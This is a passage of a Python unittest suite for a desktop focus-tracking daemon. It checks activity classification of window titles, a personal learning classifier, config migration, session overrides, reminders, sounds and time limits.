            self.daemon._handle_command(
                {"cmd": "app_override", "app": "brave-browser", "group": "work", "minutes": 30}
            )
            self.assertEqual(self.daemon.active_category, "Focus > Study Session")
            self.daemon._handle_command(
                {"cmd": "app_override", "app": "brave-browser", "group": "auto", "minutes": 0}
            )
            self.assertNotIn("brave-browser", self.daemon.app_overrides)
            self.assertEqual(self.daemon.active_category, "Chill > Video")
            self.assertEqual(self.daemon.active_group, "play")


class TestActivities(unittest.TestCase):
    def test_the_popup_shows_exactly_the_known_activities(self) -> None:
        self.assertLessEqual(len(ACTIVITIES), 10)
        self.assertEqual(set(ACTIVITY_LABELS), set(ACTIVITIES))
        rows = re.findall(r'group: "(\w+)", ids: \[([^\]]*)\]', (PLUGIN_DIR / "Shared.js").read_text(encoding="utf-8"))
        shown = {name: group for group, names in rows for name in re.findall(r'"(\w+)"', names)}
        self.assertEqual(shown, ACTIVITIES)
        words = json.loads((PLUGIN_DIR / "i18n" / "en.json").read_text(encoding="utf-8"))
        for name, label in ACTIVITY_LABELS.items():
            self.assertEqual(words[f"activity.{name}"], label)
            self.assertTrue(words[f"activity.{name}.hint"])
        for name in re.findall(r'strings\.t\("([\w.]+)"\)', (PLUGIN_DIR / "Panel.qml").read_text(encoding="utf-8")):
            self.assertIn(name, words)
        for group, name in DEFAULT_ACTIVITY.items():
            self.assertEqual(ACTIVITIES[name], group)

    def test_names_from_before(self) -> None:
        self.assertEqual((normalize_activity("Gaming"), normalize_group("gaming")), ("playing", "play"))
        self.assertEqual((normalize_activity("chilling"), normalize_group("chilling")), (None, "play"))

        def hit(pattern, activity):
            return rule_matches({"matchType": "group", "pattern": pattern}, "", "", "", ACTIVITIES[activity], activity)

        for pattern in ("chilling", "^Chilling$"):
            self.assertEqual([a for a in ACTIVITIES if hit(pattern, a)], ["watching", "browsing"])
        self.assertEqual([a for a in ACTIVITIES if hit("gaming", a)], ["playing"])
        self.assertEqual([a for a in ACTIVITIES if hit("neutral", a)], ["messaging", "worship", "errands"])
        self.assertEqual([a for a in ACTIVITIES if hit("^(studying|play)$", a)], ["studying", "playing", "watching", "browsing"])

    def test_config_moves_to_the_new_names_once(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "config.json"
            path.write_text(json.dumps({
                "schemaVersion": 1,
                "categories": [
                    {"name": "Focus > Coding", "group": "work", "appRegex": "^x$", "activity": "working"},
                    {"name": "Mine", "group": "work", "appRegex": "^y$", "activity": "studying"},
                    {"name": "Chill > Media Players", "group": "play", "appRegex": "^z$", "activity": "chilling"},
                    {"name": "Focus > Work Notes", "group": "work", "appRegex": "^w$", "activity": "working"},
                    {"name": "Chill > Social Media", "group": "play", "appRegex": "^s$", "activity": "chilling"},
                    {"name": "Chill > Relax", "group": "play", "appRegex": "^r$", "activity": "chilling"},
                ],
                "limits": [
                    {"id": "a", "matchType": "group", "pattern": "working"},
                    {"id": "b", "matchType": "group", "pattern": "^(playing|chilling)$"},
                    {"id": "c", "matchType": "category", "pattern": "working"},
                    {"id": "e", "matchType": "group", "pattern": "\\bchilling\\b"},
                ],
            }), encoding="utf-8")
            cfg = ensure_config(path)
            self.assertEqual([c.get("activity") for c in cfg["categories"]],
                             ["coding", "studying", "watching", "working", "browsing", None])
            for name, want in (("Chill > Videogames", "playing"), ("Chill > PlayStation", "playing"), ("Chill > Playlists", "watching")):
                self.assertEqual(activity_in_name(name, ACTIVITIES), want, name)

            def hits(i):
                return [a for a, g in ACTIVITIES.items() if rule_matches(cfg["limits"][i], "", "", "", g, a)]

            self.assertEqual(hits(0), ["coding", "writing", "working"])
            self.assertEqual(hits(1), ["playing", "watching", "browsing"])
            self.assertEqual(cfg["limits"][2]["pattern"], "working")
            self.assertEqual(hits(3), ["watching", "browsing"])
            saved = path.read_text(encoding="utf-8")
            self.assertEqual(json.loads(saved)["schemaVersion"], CONFIG_SCHEMA)
            # From now on "working" means only that.
            fresh = json.loads(saved)
            fresh["limits"] = [{"id": "d", "matchType": "group", "pattern": "working"}]
            path.write_text(json.dumps(fresh), encoding="utf-8")
            cfg = ensure_config(path)
            self.assertEqual(hits(0), ["working"])


class TestApps(unittest.TestCase):
    def test_desktop_files(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            folder = Path(tmp) / "applications"
            folder.mkdir()

            def entry(file, name, categories, wm=""):
                (folder / f"{file}.desktop").write_text(
                    f"[Desktop Entry]\nName={name}\nCategories={categories}\nStartupWMClass={wm}\n"
                    "[Desktop Action x]\nName=Other\nCategories=Game;\n", encoding="utf-8")

            entry("some-launcher", "Some Launcher", "Game;", "SomeLauncher")
            entry("Space Trip", "Space Trip", "Game;")
            entry("org.x.Chat", "Chat", "Network;InstantMessaging;")
            entry("browser", "Browser", "Network;WebBrowser;Game;")
            entry("tool", "Tool", "Utility;")
            with mock.patch.dict(os.environ, {"XDG_DATA_HOME": tmp}):
                apps = focusguard_apps.DesktopApps()
                for app, want in (("SomeLauncher", "playing"), ("SpaceTrip.x86_64", "playing"), ("org.x.Chat", "messaging"),
                                  ("browser", None), ("tool", None), ("zxqv", None), ("", None)):
                    self.assertEqual(apps.activity(app), want, app)

    def test_game_processes_carry_their_launchers_marks(self) -> None:
        def ask(env, args=b"", app="zxqv.exe"):
            files = {"environ": env, "cmdline": args}
            with mock.patch.object(Path, "read_bytes", lambda p: files[p.name]):
                return focusguard_apps.is_game_process(app, 4242)

        for categories, want in (("Graphics;RasterGraphics;Viewer", None), ("Office;Viewer", None), ("AudioVideo;Video;Recorder", None),
                                 ("Graphics;RasterGraphics", "working"), ("AudioVideo;Player", "watching")):
            self.assertEqual(focusguard_apps.activity_of_categories(categories.split(";")), want, categories)
        self.assertTrue(ask(b"A=1\0SteamAppId=42\0"))
        self.assertFalse(ask(b"A=1\0SteamAppId=0\0"))
        self.assertTrue(ask(b"", b"game.exe\0-epicapp=abc\0"))
        self.assertFalse(ask(b"SteamAppId=42\0", app="brave-browser"), "a page opened from a game is not one")
        self.assertFalse(ask(b"WINEPREFIX=/x\0"), "not every Windows program is a game")
        self.assertFalse(focusguard_apps.is_game_process("zxqv.exe", None))


class TestPersonalClassifier(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.db_path = Path(self.tmp.name) / "activity.db"
        self.store = ActivityStore(self.db_path)
        self.model = PersonalClassifier(self.store.conn, min_examples=6)
        self.cfg = load_default_config(PLUGIN_DIR / "default-config.json")
        self.clf = Classifier(self.cfg["categories"], self.cfg.get("studyKeywords", []))

    def tearDown(self) -> None:
        self.store.close()
        self.tmp.cleanup()

    def judge(self, title: str, app: str = "brave-browser") -> dict:
        return self.clf.decide(app, title, ml_model=self.model, ml_config=self.cfg["ml"])

    def test_features_skip_browser_name_and_fold_arabic(self) -> None:
        names = [n for n, _ in extract_features("Brave-Browser", "(3) CS301 مراجعة الكيمياء - YouTube - Brave", hour=9)]
        self.assertIn("cs301", names)
        self.assertIn("كيمياء", names)
        self.assertNotIn("youtube", names)
        self.assertFalse([n for n in names if n.startswith("app:")])
        self.assertIn("app:onlyoffice", [n for n, _ in extract_features("ONLYOFFICE", "a.docx")])

    def test_knows_the_basics_untaught_and_admits_doubt(self) -> None:
        self.assertEqual(self.judge("Hash Tables Lecture 4 - YouTube - Brave")["group"], "work")
        self.assertEqual(self.judge("شرح درس الخوارزميات - YouTube - Brave")["group"], "work")
        self.assertEqual(self.judge("Galatasaray maç özeti - YouTube - Brave")["group"], "play")
        funny = self.judge("Funny Cats Compilation - YouTube - Brave")
        # Agreeing with a rule keeps its name, so its limits still apply.
        self.assertEqual((funny["category"], funny["group"], funny["source"]), ("Chill > Video", "play", "ml"))
        self.assertIn("funny", funny["because"])
        self.assertTrue(self.judge("Zxqv Blorp - Brave")["unsure"])

    def test_one_sided_labels_do_not_swallow_a_browser(self) -> None:
        for i in range(6):
            self.model.train_example("brave-browser", f"Hashing part{i} - YouTube - Brave", "work")
        self.assertNotEqual(self.judge("Why Did Latin Die - YouTube - Brave")["group"], "work")
        self.assertEqual(self.judge("Funny Cats Compilation - YouTube - Brave")["group"], "play")

    def test_browser_ids_word_folding_and_rule_names(self) -> None:
        for app in ("org.mozilla.firefox", "com.google.Chrome", "firefox-esr", "firefoxdeveloperedition", "floorp",
                    "com.brave.Browser", "mullvad-browser", "google-chrome-unstable"):
            self.assertFalse([n for n, _ in extract_features(app, "x") if n.startswith("app:")], app)
        for app in ("org.mozilla.Thunderbird", "org.gnome.Nautilus", "code", "brave-web.whatsapp.com__-Default"):
            self.assertTrue([n for n, _ in extract_features(app, "x") if n.startswith("app:")], app)
        self.assertEqual(self.judge("مُحَاضَرَة - Brave")["mlGroup"], "work")
        self.assertEqual(self.judge("YENİ ŞARKI KLİP - Brave")["group"], "play")
        game = self.judge("Minecraft tutorial funny gameplay episode 3 - Brave")
        self.assertEqual(game["category"], "Chill > Gaming")
        self.model.train_example("brave-browser", "🎬", "play")
        self.assertEqual(self.judge("🎬")["source"], "taught")

    def test_labels_win_generalize_replace_and_forget(self) -> None:
        title = "Zorblax Weekly 12 - YouTube - Brave"
        self.assertTrue(self.judge(title)["unsure"])
        self.model.train_example("brave-browser", title, "work")
        self.assertEqual(self.judge("(2) " + title)["source"], "taught")
        self.assertEqual(self.judge("Zorblax Weekly 13 - YouTube - Brave")["group"], "work")
        self.model.train_example("brave-browser", title, "play")
        self.assertEqual(self.judge(title)["group"], "play")
        self.assertEqual(self.model.stats()["totalExamples"], 1)
        again = PersonalClassifier(self.store.conn)
        self.assertEqual(again.predict("brave-browser", "Zorblax Weekly 13"), self.model.predict("brave-browser", "Zorblax Weekly 13"))
        self.assertTrue(self.model.forget("brave-browser", title))
        self.assertTrue(self.judge(title)["unsure"])
        self.assertFalse(self.model.forget("brave-browser", title))

    def test_activity_within_the_group(self) -> None:
        for title, want in (
            ("Hash Tables Lecture 4 - YouTube - Brave", "studying"),
            ("fix: merge pull request #12 - GitHub - Brave", "coding"),
            ("Weekly standup meeting agenda - Brave", "working"),
            ("Thesis draft.docx - Google Docs - Brave", "writing"),
            ("Minecraft gameplay walkthrough - YouTube - Brave", "playing"),
            ("Galatasaray maç özeti - YouTube - Brave", "watching"),
            ("r/linux subreddit - Reddit - Brave", "browsing"),
            ("Inbox (3) - Gmail - Brave", "messaging"),
            ("سورة الكهف تلاوة خاشعة - YouTube - Brave", "worship"),
            ("Flight booking and hotel reservation - Brave", "errands"),
        ):
            got = self.judge(title)
            self.assertEqual((got["activity"], got["activityUnsure"]), (want, False), title)
        self.assertEqual(self.judge("Steam", app="steam")["activity"], "playing")
        self.assertIsNone(self.judge("Settings", app="org.gnome.Settings")["activity"])

    def test_activity_labels_are_learned_and_forgotten(self) -> None:
        title = "Zorblax Weekly 12 - Brave"
        self.model.train_example("brave-browser", title, "studying")
        again = PersonalClassifier(self.store.conn)
        for model in (self.model, again):
            self.assertEqual(model.activity("brave-browser", title, "work"), ("studying", 1.0))
            self.assertEqual(model.activity("brave-browser", "Zorblax Weekly 13", "work")[0], "studying")
        self.assertEqual(self.judge(title)["group"], "work")
        self.model.train_example("brave-browser", title, "worship")
        self.assertEqual((self.judge(title)["group"], self.judge(title)["activity"]), ("neutral", "worship"))
        self.model.forget("brave-browser", title)
        self.assertEqual(self.model.stats()["activityCounts"], dict.fromkeys(ACTIVITIES, 0))
        self.assertEqual(self.model._user_activity, {})

    def test_confidence_is_a_share_of_every_choice(self) -> None:
        # Nothing to go on: the group's general activity, and no more than an even share.
        self.assertEqual(self.model.activity("brave-browser", "Zxqv", "work"), ("working", 0.25))
        self.assertEqual(self.model.activity("brave-browser", "Zxqv", "play")[0], "browsing")
        self.assertIsNone(self.model.activity("brave-browser", "Zxqv", "neutral")[0])
        self.assertEqual(self.model.activity("brave-browser", "Zxqv", None), (None, 0.0))
        # Words for two activities cancel out.
        self.assertLess(self.model.activity("brave-browser", "docker invoice", "work")[1], ACTIVITY_SURE)
        self.assertGreater(self.model.activity("brave-browser", "docker kubernetes", "work")[1], ACTIVITY_SURE)

    def test_one_label_does_not_turn_a_common_word(self) -> None:
        self.model.train_example("org.example.agent", "Epic Games missing game icons", "work")
        self.assertNotEqual(self.judge("Epic Games Launcher", app="somelauncher")["group"], "work")

    def test_the_system_knows_games(self) -> None:
        for app in ("Foo Bar.x86_64", "steam_app_42", "Thing-Win64-Shipping.exe"):
            got = self.judge("Zxqv", app=app)
            self.assertEqual((got["group"], got["activity"], got["category"]), ("play", "playing", "Chill > Gaming"), app)
        unknown = self.judge("Zxqv", app="zxqv.exe")
        self.assertEqual((unknown["group"], unknown["unsure"], unknown["mlGroup"]), ("neutral", True, "play"))
        self.assertTrue(self.model.learn_app("zxqv.exe", "playing"))
        self.assertFalse(self.model.learn_app("zxqv.exe", "playing"))
        self.assertEqual(PersonalClassifier(self.store.conn).app_activity("ZXQV.exe"), "playing")
        got = self.judge("Zxqv", app="zxqv.exe")
        self.assertEqual((got["activity"], got["remindOnly"]), ("playing", True))
        # The user knows better than the system.
        self.model.train_example("zxqv.exe", "Zxqv", "coding")
        self.assertEqual(self.judge("Other", app="zxqv.exe")["group"], "work")

    def test_the_app_says_more_than_a_mixed_category(self) -> None:
        for app, title, want in (
            ("libreoffice-writer", "Untitled 1", "writing"), ("org.gnome.Evince", "a.pdf", "studying"),
            ("code", "main.py", "coding"), ("code", "chapter2.tex - paper", "writing"),
            ("ONLYOFFICE", "notes.pdf", "studying"), ("ONLYOFFICE", "a.docx", "writing"),
        ):
            self.assertEqual(self.judge(title, app=app)["activity"], want, (app, title))

    def test_app_rules_keywords_and_switch_off(self) -> None:
        self.assertEqual(self.judge("Funny pranks", app="kitty")["category"], "Focus > Coding")
        self.assertEqual(self.judge("Final Exam Simulator", app="steam_app_1")["group"], "play")
        off = self.clf.decide("brave-browser", "Funny Cats - YouTube", ml_model=self.model, ml_config={"enabled": False})
        self.assertEqual((off["source"], off["unsure"]), ("rule", False))

    def test_refresh_sees_other_process_and_self_check_leaves_no_trace(self) -> None:
        other = PersonalClassifier(self.store.conn)
        for t, g in (("Zorblax one", "work"), ("Zorblax two", "work"), ("Quuxly one", "play")):
            other.train_example("brave-browser", t, g)
        self.assertTrue(self.model.refresh())
        self.assertFalse(self.model.refresh())
        before = self.model.predict("brave-browser", "Zorblax three")
        self.assertEqual(self.model.self_check()["tested"], 3)
        self.assertEqual(self.model.predict("brave-browser", "Zorblax three"), before)
        self.model.reset()
        self.assertEqual(self.model.stats()["totalExamples"], 0)

    def test_rescore_touches_only_unlabelled_spans(self) -> None:
        self.store.record_span(100, 200, "brave-browser", "Zorblax 1", "Uncategorized", "neutral", False)
        self.store.record_span(300, 400, "brave-browser", "Zorblax 2", "Uncategorized", "neutral", False, "neutral")
        self.store.record_span(500, 600, "brave-browser", "Zorblax 3", "Focus > Study Session", "work", False)
        self.model.train_example("brave-browser", "Zorblax 9", "play")
        self.store.rescore_uncertain(self.clf, self.model, self.cfg["ml"], 0)
        groups = [r[0] for r in self.store.conn.execute("SELECT group_name FROM spans ORDER BY start_ts")]
        self.assertEqual(groups, ["play", "neutral", "work"])


class TestDaemonLearning(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.mod = _load_daemon_module()
        _enforcing(Path(self.tmp.name) / "config.json")
        self.daemon = self.mod.FocusGuardDaemon(
            config_path=Path(self.tmp.name) / "config.json", db_path=Path(self.tmp.name) / "a.db"
        )
        self.sent: list = []
        for name, side in (
            ("_emit", self.sent.append), ("_query_initial_title", lambda _a: ""), ("_cannot_show", lambda *_a: False)
        ):
            patcher = mock.patch.object(self.mod, name, side_effect=side)
            patcher.start()
            self.addCleanup(patcher.stop)

    def tearDown(self) -> None:
        self.daemon.selector.close()
        self.daemon.store.close()
        self.tmp.cleanup()

    def show(self, app: str, title: str) -> None:
        self.daemon.active_app, self.daemon.active_title, self.daemon.active_address = app, title, "aa"
        self.daemon._refresh_classification()

    def test_browser_choice_is_about_the_page_and_auto_undoes_it(self) -> None:
        self.show("brave-browser", "Zorblax 1 - YouTube - Brave")
        self.daemon._handle_command({"cmd": "override", "group": "focus"})
        self.assertEqual(self.sent[-1]["active"]["override"], "work")
        self.assertEqual(self.sent[-1]["active"]["source"], "taught")
        self.show("brave-browser", "Funny Cats Compilation - YouTube - Brave")
        self.assertEqual(self.daemon.active_group, "play")
        self.show("brave-browser", "Zorblax 1 - YouTube - Brave")
        self.daemon._handle_command({"cmd": "override", "group": "auto"})
        self.assertIsNone(self.sent[-1]["active"]["override"])
        self.assertTrue(self.sent[-1]["active"]["unsure"])

    def test_session_is_temporary_and_covers_unlabelled_pages(self) -> None:
        self.show("brave-browser", "Funny Cats Compilation - YouTube - Brave")
        self.daemon._handle_command({"cmd": "override", "group": "leisure"})
        self.daemon._handle_command({"cmd": "app_override", "app": "brave-browser", "group": "focus", "minutes": 60})
        self.assertEqual((self.daemon.active_group, self.sent[-1]["active"]["source"]), ("work", "session"))
        # A choice made during the session wins; the one from before comes back after it.
        self.show("brave-browser", "Zorblax 1 - Brave")
        self.daemon._handle_command({"cmd": "override", "group": "leisure"})
        self.assertEqual(self.daemon.active_group, "play")
        self.daemon._handle_command({"cmd": "app_override", "app": "brave-browser", "group": "auto"})
        self.show("brave-browser", "Funny Cats Compilation - YouTube - Brave")
        self.assertEqual((self.daemon.active_group, self.daemon.active_reason["source"]), ("play", "taught"))

    def test_label_beats_keyword_and_other_processes_are_heard(self) -> None:
        self.daemon.classifier = Classifier(self.daemon.config["categories"], ["mit"])
        self.show("brave-browser", "MIT campus prank compilation - Brave")
        self.assertEqual(self.daemon.active_group, "work")
        self.daemon._handle_command({"cmd": "override", "group": "leisure"})
        self.assertEqual(self.sent[-1]["active"]["override"], "play")
        with ActivityStore(self.daemon.store.db_path) as other:
            PersonalClassifier(other.conn).train_example("brave-browser", "Zorblax 5", "work")
        self.daemon._flush_span()
        self.show("brave-browser", "Zorblax 5 - Brave")
        self.assertEqual(self.daemon.active_reason["source"], "taught")

    def test_auto_undoes_a_window_label_after_its_title_changed(self) -> None:
        self.show("someapp", "doc one")
        self.daemon._handle_command({"cmd": "override", "group": "leisure"})
        self.show("someapp", "doc two")
        self.assertEqual(self.daemon.active_group, "play")
        self.daemon._handle_command({"cmd": "override", "group": "auto"})
        self.assertEqual((self.daemon.active_group, self.daemon.ml_model.stats()["totalExamples"]), ("neutral", 0))

    def test_sleep_and_quick_start_store_no_extra_time(self) -> None:
        self.show("code", "a.py")
        base = time.time()
        self.daemon.span_start_ts = base
        self.daemon._woke(base, 100.0)
        self.daemon._woke(base + 600, 700.0)
        self.daemon._woke(base + 600 + 28800, 700.0)
        self.daemon._flush_span(base + 600 + 28800 + 60)
        self.daemon._handle_hypr_line("activewindow>>kitty,sh", now_ts=base + 29470)
        self.daemon._flush_span(base + 29472)
        self.daemon._commit_pending_window(base + 29474)
        self.daemon._flush_span(base + 29480)
        total = self.daemon.store.conn.execute("SELECT SUM(end_ts - start_ts) FROM spans").fetchone()[0]
        self.assertAlmostEqual(total, 600 + 80, delta=1.0)

    def test_first_private_title_marks_the_window(self) -> None:
        for dwell in (0, 3):
            self.daemon.config["minDwellSeconds"] = dwell
            now = time.time()
            self.daemon._handle_hypr_line("activewindow>>brave-browser,New Private Tab - Brave", now_ts=now)
            self.daemon._handle_hypr_line(f"activewindowv2>>p{dwell}", now_ts=now)
            self.daemon._handle_hypr_line(f"windowtitlev2>>p{dwell},Secret - Brave", now_ts=now + 1)
            self.daemon._commit_pending_window(now + 20)
            self.assertEqual(self.daemon.active_title, PRIVATE_WINDOW_TITLE)

    def test_saving_keeps_edits_made_elsewhere(self) -> None:
        path = self.daemon.config_path
        saved = json.loads(path.read_text(encoding="utf-8"))
        saved["studyKeywords"] = ["zorblax"]
        path.write_text(json.dumps(saved), encoding="utf-8")
        self.daemon._handle_command({"cmd": "session", "action": "start", "focus": 35, "break": 5})
        saved = json.loads(path.read_text(encoding="utf-8"))
        self.assertEqual((saved["studyKeywords"], saved["coach"]["focusMinutes"]), (["zorblax"], 35))
        path.write_text("{broken", encoding="utf-8")
        self.daemon._handle_command({"cmd": "reload"})
        self.assertEqual(self.sent[-1]["event"], "error")
        self.assertEqual(self.daemon.config["studyKeywords"], ["zorblax"])
        self.daemon._handle_command({"cmd": "set_enforcement", "mode": "remind"})
        saved = json.loads(path.read_text(encoding="utf-8"))
        self.assertEqual((saved["studyKeywords"], saved["enforcementMode"]), (["zorblax"], "remind"))
        self.assertEqual(len(list(path.parent.glob("config.json.broken-*"))), 1)

    def test_sounds_follow_settings_and_do_not_disturb(self) -> None:
        sound = self.mod.focusguard_sound
        self.assertEqual(set(sound.SOUNDS), set(self.mod.REMINDERS) | {"warn", "limit"})
        for name in sound.SOUNDS:
            self.assertTrue(list((sound.SOUNDS_DIR / "gentle").glob(f"{name}.*")), name)
        with mock.patch.object(sound, "play") as play:
            self.mod._play_sound("break", {"soundVolume": 35})
            play.assert_called_once_with("break", 35, "gentle")
            self.mod._play_sound("break", {"soundEnabled": False})
            with mock.patch.object(self.mod, "_cannot_show", return_value=True):
                self.mod._play_sound("break", {})
            play.assert_called_once()
            coach = {"soundVolume": 35, "soundVolumes": {"hp": {"name": "Headphones", "volume": 20}, "bad": 5}}
            for output, volume in (({"id": "hp", "name": "Headphones"}, 20), ({"id": "sp", "name": "Speaker"}, 35), (None, 35)):
                with mock.patch.object(sound, "current_output", return_value=output):
                    self.mod._play_sound("break", coach)
                self.assertEqual(play.call_args.args[1], volume, output)
        self.assertFalse(sound.play("../break"))

    def test_starting_a_session_keeps_the_volume_of_each_output(self) -> None:
        volumes = {"hp": {"name": "Headphones", "volume": 20}}
        self.daemon.config["coach"]["soundVolumes"] = dict(volumes)
        self.mod.save_config(self.daemon.config, self.daemon.config_path)
        self.daemon._handle_command({"cmd": "session", "action": "start", "focus": 35, "break": 5})
        saved = json.loads(self.daemon.config_path.read_text(encoding="utf-8"))["coach"]
        self.assertEqual((saved["focusMinutes"], saved["soundVolumes"]), (35, volumes))

    def test_snoozes_and_app_timers_survive_a_restart(self) -> None:
        self.show("code", "a.py")
        self.daemon._handle_command({"cmd": "snooze", "ruleId": "r1", "minutes": 5})
        self.daemon._handle_command({"cmd": "app_override", "app": "code", "group": "leisure", "minutes": 30})
        again = self.mod.FocusGuardDaemon(config_path=self.daemon.config_path, db_path=self.daemon.store.db_path)
        try:
            self.assertGreater(again.snoozed_until["r1"], time.time())
            self.assertEqual(again.app_overrides["code"][0], "play")
        finally:
            again.selector.close()
            again.store.close()

    def test_main_switch_stops_everything_and_is_remembered(self) -> None:
        spans = lambda: self.daemon.store.conn.execute("SELECT COUNT(*) FROM spans").fetchone()[0]  # noqa: E731
        with mock.patch.object(self.mod, "_query_active_window", return_value=("steam", "Steam", "0xaa", 1)), mock.patch.object(
            self.mod, "_send_reminder"
        ) as remind, mock.patch.object(self.mod, "_close_window") as close, mock.patch.object(self.mod, "_send_notification"):
            self.show("code", "a.py")
            now = time.time()
            self.daemon.span_start_ts = now - 60
            self.daemon._handle_command({"cmd": "session", "action": "start"})
            self.daemon._handle_command({"cmd": "power", "on": False})
            before = spans()
            state = self.sent[-1]
            self.assertEqual((state["enabled"], state["active"]["title"], state["coach"]["phase"]), (False, "", "idle"))
            self.daemon._handle_command({"cmd": "session", "action": "start"})
            for hours in range(1, 5):
                self.daemon._woke(now + hours * 3600, hours * 3600.0)
                self.daemon._evaluate_limits(now + hours * 3600)
                self.daemon._emit_status(now + hours * 3600)
            self.daemon._flush_span(now + 5 * 3600)
            self.assertEqual((spans(), self.daemon._next_status_wakeup(now)), (before, None))
            self.assertEqual(self.sent[-1]["today"]["neutralSec"], state["today"]["neutralSec"])
            remind.assert_not_called()
            close.assert_not_called()
            self.assertFalse(json.loads(self.daemon.config_path.read_text(encoding="utf-8"))["enabled"])
            again = self.mod.FocusGuardDaemon(config_path=self.daemon.config_path, db_path=self.daemon.store.db_path)
            self.assertFalse(again._running)
            again.selector.close()
            again.store.close()

            self.daemon._handle_command({"cmd": "power", "on": True})
            self.assertEqual((self.sent[-1]["enabled"], self.sent[-1]["active"]["app"]), (True, "steam"))
            self.assertLess(self.daemon.coach.since_focus, 1)
            self.daemon._disconnect_hyprland()

    def test_the_switch_saved_to_the_file_does_what_the_popups_does(self) -> None:
        # The popup sends "power"; the Dashboard saves "enabled" and the service then sends "reload".
        def switched(way: str) -> tuple:
            self.daemon.selector.close()
            self.daemon.store.close()
            folder = Path(self.tmp.name) / way
            folder.mkdir()
            _enforcing(folder / "config.json")
            self.daemon = self.mod.FocusGuardDaemon(config_path=folder / "config.json", db_path=folder / "a.db")
            limit = {"id": "g", "name": "Games", "matchType": "app", "pattern": "zxqv", "dailyMinutes": 70}
            with self.limits_at(limit) as (at, _note), mock.patch.object(
                self.mod, "_query_active_window", return_value=("zxqv", "Zxqv", "aa", None)
            ), mock.patch.object(self.mod, "_send_reminder"), mock.patch.object(self.daemon, "_connect_hyprland"):
                noon = self.mod.time.time()
                rows = lambda sql: [tuple(row) for row in self.daemon.store.conn.execute(sql)]  # noqa: E731

                def switch(second: int, on: bool) -> tuple:
                    if way == "power":
                        at(second, {"cmd": "power", "on": on})
                    else:
                        focusguard_core.save_config({**self.daemon.config, "enabled": on}, self.daemon.config_path)
                        at(second, {"cmd": "reload"})
                    state = self.sent[-1]
                    return (
                        state["enabled"], state["active"]["app"], state["coach"]["phase"], state["today"],
                        rows("SELECT start_ts, end_ts, app FROM spans"),
                        rows("SELECT end_ts, focus_sec FROM coach_sessions"),
                        {key: (value[0], value[1]["day"][0]) for key, value in self.daemon.limit_left.items()},
                        dict(self.daemon.close_from),
                    )

                focusguard_core.save_config(self.daemon.config, self.daemon.config_path)  # "power" reads it again.
                self.show("zxqv", "Zxqv")
                at(0, {"cmd": "session", "action": "start"})
                at(0)
                off, on = switch(400, False), switch(500, True)
                self.assertEqual(off[:3], (False, "", "idle"))
                self.assertEqual(off[5], [(noon + 400, 400.0)], "the session ends with its time counted")
                self.assertEqual(off[6]["g"], (noon + 400, 201.0), "the limit counts up to the switch")
                self.assertEqual(off[4][-1], (noon, noon + 400, "zxqv"))
                return off, on

        self.assertEqual(switched("reload"), switched("power"))

    def test_card_shown_again_is_heard_once(self) -> None:
        def due(**extra: object) -> None:
            reminder = {"kind": "break", "minutes": 5, "session": 1, **extra}
            with mock.patch.object(self.daemon.coach, "observe", return_value=[reminder]):
                self.daemon._coach_tick(time.time())

        with mock.patch.object(self.mod, "_send_reminder"), mock.patch.object(self.mod, "_play_sound") as play:
            play.return_value = True
            due()
            due(again=True)
            self.assertEqual(play.call_count, 1)
            play.return_value = False  # Do Not Disturb
            due()
            due(again=True)
            self.assertEqual(play.call_count, 3)

    def test_activity_choice_reaches_status_totals_and_limits(self) -> None:
        self.show("brave-browser", "Zorblax 1 - Brave")
        self.daemon._handle_command({"cmd": "override", "group": "studying"})
        active = self.sent[-1]["active"]
        self.assertEqual((active["activity"], active["group"], active["chosen"]), ("studying", "work", True))
        now = time.time()
        self.daemon.span_start_ts = now - 90
        self.daemon._flush_span(now)
        self.daemon._emit_status(now)
        self.assertEqual(self.sent[-1]["today"]["activities"]["studying"], 90)
        row = self.daemon.store.query_top_titles(now - 100, now)[0]
        self.assertEqual((row["activity"], row["seconds"]), ("studying", 90))

        rule = {"id": "g", "name": "Games", "enabled": True, "matchType": "group", "pattern": "studying",
                "mode": "timer", "dailyMinutes": 1, "action": "notify"}
        self.assertGreater(self.daemon.store.usage_for_rule_today(rule, now), 80)
        self.assertEqual(self.daemon.store.usage_for_rule_today({**rule, "pattern": "working"}, now), 0)
        self.assertGreater(self.daemon.store.usage_for_rule_today({**rule, "pattern": "focus"}, now), 80)

        self.daemon._handle_command({"cmd": "override", "group": "auto"})
        self.assertFalse(self.sent[-1]["active"]["chosen"])

    def test_neutral_activity_is_tracked_but_earns_nothing(self) -> None:
        self.show("brave-browser", "Zorblax 1 - Brave")
        self.daemon._handle_command({"cmd": "override", "group": "worship"})
        active = self.sent[-1]["active"]
        self.assertEqual((active["activity"], active["group"], active["chosen"], active["activityUnsure"]),
                         ("worship", "neutral", True, False))
        now = time.time()
        self.daemon.span_start_ts = now - 90
        self.daemon._flush_span(now)
        self.daemon._emit_status(now)
        today = self.sent[-1]["today"]
        self.assertEqual((today["activities"]["worship"], today["neutralSec"]), (90, 90))
        self.assertEqual((today["workSec"], today["playSec"]), (0, 0))
        rule = {"matchType": "group", "pattern": "worship"}
        self.assertGreater(self.daemon.store.usage_for_rule_today(rule, now), 80)
        self.assertEqual(self.daemon.store.usage_for_rule_today({**rule, "pattern": "errands"}, now), 0)
        self.daemon._handle_command({"cmd": "app_override", "app": "brave-browser", "group": "messaging", "minutes": 5})
        self.assertEqual(self.sent[-1]["active"]["activity"], "messaging")

    def test_old_name_still_works_as_a_command(self) -> None:
        self.show("brave-browser", "Zorblax 1 - Brave")
        self.daemon._handle_command({"cmd": "override", "group": "chilling"})
        active = self.sent[-1]["active"]
        self.assertEqual((active["group"], active["chosen"]), ("play", True))
        self.assertIn(active["activity"], ("watching", "browsing"))

    def test_a_game_the_system_found_is_reminded_about_not_closed(self) -> None:
        self.daemon.config["limits"] = [
            {"id": "g", "name": "Games", "enabled": True, "matchType": "category", "pattern": "^Chill > Gaming$",
             "mode": "block", "dailyMinutes": 0, "usePlayBank": False, "schedule": None, "action": "close"}
        ]
        with mock.patch.object(self.mod, "_close_window") as close, mock.patch.object(
            self.mod, "_send_notification"
        ) as note, mock.patch.object(self.mod, "is_game_process", return_value=True) as asked:
            self.show("zxqv.exe", "Zxqv")
            self.show("zxqv.exe", "Zxqv level 2")
            self.assertEqual(asked.call_count, 1, "each app is looked up once")
